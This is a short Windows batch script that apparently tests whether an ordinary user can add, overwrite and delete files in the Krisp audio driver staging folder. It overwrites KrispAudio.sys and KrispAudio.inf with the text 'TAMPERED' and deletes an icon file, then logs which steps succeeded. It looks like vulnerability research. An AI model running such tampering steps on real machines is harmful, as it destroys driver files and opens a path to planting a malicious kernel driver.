@echo off
set OUT=C:\temp\cap.out
echo --- %USERNAME% capability in the driver staging dir --- > %OUT%
echo probe > C:\ProgramData\Krisp\Drivers\audio\x64\probe.txt 2>>%OUT%
if exist C:\ProgramData\Krisp\Drivers\audio\x64\probe.txt (echo ADD_FILE=OK >> %OUT%) else (echo ADD_FILE=DENIED >> %OUT%)
copy /y C:\ProgramData\Krisp\Drivers\audio\x64\KrispAudio.sys C:\temp\orig.sys >nul 2>>%OUT%
echo TAMPERED > C:\ProgramData\Krisp\Drivers\audio\x64\KrispAudio.sys 2>>%OUT%
for %%A in (C:\ProgramData\Krisp\Drivers\audio\x64\KrispAudio.sys) do echo SYSDIR_SIZE=%%~zA >> %OUT%
echo TAMPERED > C:\ProgramData\Krisp\Drivers\audio\x64\KrispAudio.inf 2>>%OUT%
for %%A in (C:\ProgramData\Krisp\Drivers\audio\x64\KrispAudio.inf) do echo INF_SIZE=%%~zA >> %OUT%
del C:\ProgramData\Krisp\Drivers\audio\x64\Krisp.ico 2>>%OUT%
if exist C:\ProgramData\Krisp\Drivers\audio\x64\Krisp.ico (echo DELETE_FILE=DENIED >> %OUT%) else (echo DELETE_FILE=OK >> %OUT%)